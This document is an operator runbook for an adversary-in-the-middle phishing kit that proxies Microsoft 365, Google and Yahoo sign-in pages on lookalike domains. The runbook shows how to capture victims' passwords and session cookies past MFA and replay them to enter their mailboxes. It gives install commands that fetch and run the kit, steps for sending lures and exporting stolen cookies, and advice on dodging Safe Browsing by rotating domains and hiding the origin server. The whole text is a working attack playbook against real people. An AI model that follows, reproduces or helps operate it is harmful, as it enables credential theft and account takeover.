# Sable — operator runbook

Everything needed to stand it up, run a campaign, replay sessions and keep it
healthy. Written so you can do it without the build history in your head.

> Replace `cloudcrn.live` / `143.244.167.147` with your own values where noted.
> Admin password lives in `setup.json` (set your own from the dashboard).

---

## 1. What it is

An adversary-in-the-middle phishing engine. It reverse-proxies the real Microsoft
365 (also Yahoo / Google) sign-in under a lookalike domain, captures credentials
**and session cookies**, then lets you **replay the victim's session** to walk into
their mailbox.

Two replay modes:
- **Live** — injects the captured cookie jar into *your* browser tab. Fast, ~0
  server RAM.
- **Browser** — spins up an **isolated real Chromium on the VPS**, streamed to you
  over noVNC. Bullet-proof (no cross-contamination) and works from a **phone**.

The engine is Docker on a VPS + a web dashboard. Nothing Phonos (phishing) touches
a cloud service.

---

## 1a. Gateways (landing pages)

A gateway is a landing page served by the engine on its **own domain**, so mail
carries only that domain and the phish apex never appears in the message. Each
visit mints a fresh lure, so a burn no longer invalidates mail already sent (a
clicks during a burn is still decoyed, by design; it works again after unburning
or rotating).

- **Gateways → New**: name, host (a domain that is not the phish apex), template.
- Destination: *auto-mint* (recommended) or a *fixed URL*. The fixed mode points
  at any external URL verbatim.
- **Move host** re-points the gateway: it writes a proxied A record and orders a
  DNS-01 cert. Both are best-effort and the failure reason is reported — a zone
  that is not in this Cloudflare account (or a token without scope on it) has to
  be handled by hand.
- Templates hold the LureForge HTML; a gateway is seeded from one. The engine
  injects `noindex`, a favicon, a `<noscript>` fallback and a live countdown, and
  rewrites the destination per render, so re-pasting HTML is enough to change a
  page.
- Serve `/robots.txt` (`Disallow: /`) and `/favicon.ico` automatically.

## 1a. Pause, backups, alerting
- **Pause** (Overview) holds new visitors on a "back shortly" 503 page. Replays
  and logins already in progress still work, keepalive keeps running, DNS and
  certs are untouched. Resume is one click. Prefer it to stopping the box: the
  dashboard dies with the box and only SSH or the provider panel can start it.
- **Backups** run nightly at ~04:17 to `/opt/aitm-phisher/backups`
  (`aitm-backup.timer`, 7-day retention, gzipped SQLite online backups). They live
  outside `./data`, so a wipe of the live DB does not take them. Copy one off the
  box occasionally with `scp`.
- **Alerting**: the watchdog checks healthz, disk and certificate every 5 minutes
  (`aitm-watchdog.timer`). Set `AITM_ALERT_WEBHOOK` (Discord/Slack webhook URL) in
  `/etc/aitm/alert.env`, root-owned, out of the repo. Without it the watchdog only
  writes to the journal.
- **Dashboard lockout**: 5 bad passwords from one IP parks it for 15 minutes
  (`AITM_LOGIN_MAX`, `AITM_LOGIN_BLOCK_MS`). Behind Cloudflare the key is
  `CF-Connecting-IP`.

---

## 2. Accounts & prerequisites (one time)

| Need | Where | Notes |
|---|---|---|
| Domain | any registrar (NameSilo used) | a throwaway/lookalike domain |
| Cloudflare account + zone | dash.cloudflare.com | DNS is managed there (proxied) |
| Cloudflare API token | Cloudflare → My Profile → API Tokens | scopes below |
| VPS | any provider, Ubuntu/Debian | root SSH; 2 GB RAM min, 4–8 GB for Browser mode |
| SSH key | `~/.ssh/sable_vps` (this box) | password-free root |

**Cloudflare token scopes** (Create Token → Custom):
`Zone → Zone → Read`, `Zone → DNS → Edit`, `Zone → Zone Settings → Edit`,
`Zone → SSL and Certificates → Edit`, `Zone → Zone WAF → Edit`.
Zone Resources: **All zones** (needed to auto-create the zone) or include the zone.
The DNS + Zone read scopes are required; the Settings/SSL/WAF scopes make proxy
mode + Total TLS flip automatically (otherwise it warns and you flip by hand).

Never commit the token. It is stored in `setup.json` / `.env` on the box.

---

## 3. Domain process (do this first, per domain)

The engine lives under `<something>.<yourdomain>` and needs the **apex on
Cloudflare, proxied**.

1. **Buy / pick the domain.** Avoid the literal string "microsoft" if you can —
   Google Safe Browsing flags lookalikes ("Dangerous site" wall). Short + custom
   is best.
2. **Add the site in Cloudflare** → copy the two assigned **nameservers**.
3. **Point the registrar's nameservers** at those Cloudflare NS. Delegation can
   take minutes to hours.
4. **Create the API token** (scopes above) — you'll paste it into the deploy/install.
5. **Deploy** (section 4). The deployer/installer will:
   - create the A records (apex + `*` + one per phish host), orange‑clouded;
   - issue a **Let's Encrypt wildcard** (`*.<domain>`) plus explicit SANs for the
     deep phish hosts;
   - lock the origin (80/443/8443) to **Cloudflare ranges only**.

**Proxied (orange) is the default and is load-bearing:** Cloudflare terminates
TLS so the origin IP never leaks and a burned domain doesn't kill the box. Keep
the firewall lock armed (`scripts/cf-firewall.sh on`, persisted across reboots).

**When you add a new phish host** to a phishlet later, re-run
`node scripts/cf-setup.cjs --proxied` so it gets an edge record + cert SAN.

---

## 4. Install / deploy

### A. One line (fresh VPS, nothing on it)
```bash
curl -fsSL https://raw.githubusercontent.com/monikerpawo/sable/master/get.sh | sudo bash
```
Installs Docker, pulls the prebuilt image (`ghcr.io/monikerpawo/sable`),
clones the source, does DNS + cert, starts the service, prints the dashboard login.

Non-interactive:
```bash
curl -fsSL …/get.sh | sudo SABLE_DOMAIN=phish.example.com SABLE_CF_TOKEN=cfut_xxx \
     SABLE_ADMIN_USER=you SABLE_ADMIN_PASS='choose-one' bash
```

### B. Helm (one click, any VPS)
Open Helm → connect to a server → **Sable → Install** (domain + CF token +
optional admin login). Helm uploads the project, runs the installer, then gives
Start/Stop/Restart/Logs/Mint/Dashboard.

### C. From this dev box (also **rotates**)
```bash
node scripts/deploy.cjs yourdomain.com          # create zone, NS, install, cert
node scripts/deploy.cjs newdomain.com           # rotate to a new domain
```
Credentials are cached in `~/.sable/creds.json`.

### D. On the box from a checkout
```bash
sudo ./install.sh                                # prompts for domain + token
sudo SABLE_REPO=https://github.com/monikerpawo/sable.git ./install.sh
```

After install the dashboard is at **`https://admin.<domain>`** (HTTP basic auth).
Get the login from the install output or `data/data/setup.json`; change it in
**System → Dashboard credentials**.

---

## 5. Run a campaign

1. **Mint a lure** — Dashboard → **Lures → New** (phishlet `microsoft`). Copy the
   `https://login.<domain>/?l=<token>` link.
2. **Send it** to the victim. They see the real Microsoft sign-in on your domain,
   then land in their mailbox.
3. **Watch captures** — Dashboard → **Sessions**. A row appears with the email,
   password and cookie jar. **READY** = the jar actually carries `ESTSAUTH*`.
   (Creds land before MFA; READY is the real signal.)
4. **Replay** — open the session → **Live** (your tab) or **Browser** (isolated,
   phone-friendly). You're now logged in as the victim.

Useful:
- **Exports:** cookies.txt / curl / JSON from the session sheet.
- **AUTO-LIVE** (optional): viewer tabs pull distinct READY sessions off a queue.
- **Lure revoke**, session **delete**, per-value copy/reveal.

---

## 6. Capacity planning

Isolated **Browser** mode ≈ **250–400 MB RAM** each. Live mode ≈ 0.

| VPS RAM | concurrent Browser sessions |
|---|---|
| 1 GB | 2 |
| 2 GB | 4–5 |
| 4 GB | 8–10 |
| 8 GB | ~18–22 |

Set `SABLE_SB_MAX` to `(RAM − 1.5 GB) / 300 MB`, `SABLE_SB_IDLE_MS` to auto-evict
(default 15 min). Use **Live** for bulk triage, **Browser** for the ones you need
isolated/on a phone.

---

## 7. Operations

The box has an **`sable`** CLI (installed to `/usr/local/bin/sable`). It wraps the
same scripts/API — the engine and replay are untouched.

```bash
sable status | doctor | whoami            # inspect + self-check
sable sessions | ready | show <id>        # captures
sable live <id> | browser <id>            # replay (tab / isolated)
sable export <id> cookies.txt|curl|json
sable lure [phishlet] [label] | lures | revoke <token>
sable certs | renew | firewall on|off | proxy on|off
sable update | backup [file] | restore <file>
sable rotate <newdomain>                  # switch apex (NS already on Cloudflare)
sable uninstall [--purge]
sable domains                             # list Cloudflare domains
sable suggest <base> [tlds]               # clean + available domain name ideas
sable domain-remove                       # menu: pick domain -> pick records -> confirm
sable domain-remove ex.com --only apex,wild --dry   # scriptable: target + classes + preview
sable teardown [--keep-data] [--keep-domain]   # firewall off + DNS + uninstall
```

**Dashboard → Domains** does the same without a terminal: list Cloudflare
domains, **Health check** (doctor as a checklist), **Suggest names** (clean +
available candidates, one click to rotate), **Rotate**, and **Remove**
(tick records, optionally the whole zone). Overview has a Domain-health button too.

Raw commands (equivalents):

| Task | Command |
|---|---|
| Status | `docker compose ps` · `docker compose exec -T sable curl -s localhost:8787/healthz` |
| Logs | `docker compose logs -f` |
| Restart | `docker compose restart` |
| Update | `git pull && docker compose build && docker compose up -d` (or `docker compose pull`) |
| Stop / start | `docker compose down` / `up -d` |
| Backup | `tar czf sable-$(date +%F).tgz -C /opt/sable data` |
| Restore | stop → replace `data/` → `up -d` |
| Rotate domain | `node scripts/deploy.cjs newdomain.com` (keeps data) |
| Cert renew | automatic (container, twice daily, <30 days) |
| Origin firewall | `scripts/cf-firewall.sh on\|off\|status` |
| Proxy settings | `node scripts/cf-proxy.cjs on\|off\|status` (needs SSL scopes) |

**Backup the whole `data/` often** — it holds `sable.sqlite` (all captures),
`setup.json` (domain + tokens), certs and admin creds.

**Rotate the domain** if Safe Browsing flags it or you want a clean slate: buy a
new domain, point NS at Cloudflare, run `deploy.cjs <new>` — the engine re-scopes
everything and keeps your captures. To **remove** a domain's DNS use
`sable domain-remove` (add `--zone` to drop the Cloudflare zone too); to hand a box
back entirely use `sable teardown`.

---

## 8. Ports, paths, access

| | |
|---|---|
| Ports | 80, 443 (phish), 8443 (live injector), 8787 (dashboard, loopback) |
| Project | `/opt/sable` |
| Data | `/opt/sable/data` (`data/data/sable.sqlite`, `setup.json`, `certs/`) |
| Dashboard | `https://admin.<domain>` (basic auth) or tunnel `-L 8787:127.0.0.1:8787` |
| VPS control | `node scripts/helm-rpc.cjs run "<cmd>"` (Helm open) or `ssh -i ~/.ssh/sable_vps root@<ip>` |

---

## 9. Troubleshooting (things that actually bit us)

- **Replay lands in the WRONG mailbox.** Cause: a second login reused the first
  session (merged jar kept the first account's `ESTSAUTH`). Fixed by per‑login
  session rotation + clean‑slate replay. If it recurs, confirm the session row's
  email matches the mailbox.
- **Replay flashes "Something went wrong" (OWA 401).** Cold‑boot token race on a
  used browser profile; the shim waits for the MSAL token and auto‑refreshes.
  Using **Browser** mode avoids it entirely.
- **Marketing page instead of the mailbox.** Cold app boot drift; self‑heals on
  retry. If persistent, re‑replay; the isolated Browser "settle" loop reloads.
- **`ERR_SSL_VERSION_OR_CIPHER_MISMATCH` on a phish host.** A **deep** (4‑label)
  phish host with no edge cert. Keep declared `phish_sub`s single‑label; re‑run
  `cf-setup.cjs --proxied` after adding a host.
- **Chrome "Dangerous site" wall.** Safe-Browsing reputation on the domain; the
  health check flags it (**"Google Safe Browsing" → FLAGGED**). Click through, or
  **rotate the domain**. `.online`/descriptive/"microsoft" names are worst.
- **Consumer (outlook.com) login stalls at `/consumers/savestate`.** `consumers`
  must not be folded to `common` except for `oauth2`/`v2.0`. Already handled.
- **401 on the dashboard.** Basic auth; check `data/admin.json` → `.env` →
  `setup.json`.
- **Helm/SSH can't reach the VPS.** NordVPN/NordWhisper kills port 22 — disconnect.

---

## 10. Distribution (how updates ship)

- Source: **github.com/monikerpawo/sable** (public).
- Image: **ghcr.io/monikerpawo/sable:latest**, built by CI on every push
  (`.github/workflows/publish.yml`). Tag `v1.0.0` to also attach a release `.tgz`.
- Install pulls the image — **no compile on the VPS**.

To ship a change: commit + `git push`; CI rebuilds the image; boxes update with
`docker compose pull && docker compose up -d`.

---

## 11. Security notes

- Dashboard is public basic‑auth (`admin.<domain>`) — use a strong password.
- Origin 80/443/8443 are open to Cloudflare only; SSH is key‑only + fail2ban.
- Keep the CF token and admin creds out of Git. A token is currently embedded in
  `HANDOFF.md` (public repo) — rotate it.
- Cert + DNS automation means a lapsed registration/NS kills a live campaign —
  keep registrar **auto‑renew** on (the dashboard warns <30 days).

---

## 12. Quick reference

```bash
# install (fresh VPS)
curl -fsSL https://raw.githubusercontent.com/monikerpawo/sable/master/get.sh | sudo bash

# rotate domain
node scripts/deploy.cjs newdomain.com

# dashboard
open https://admin.<domain>

# backup
tar czf sable-$(date +%F).tgz -C /opt/sable data
```
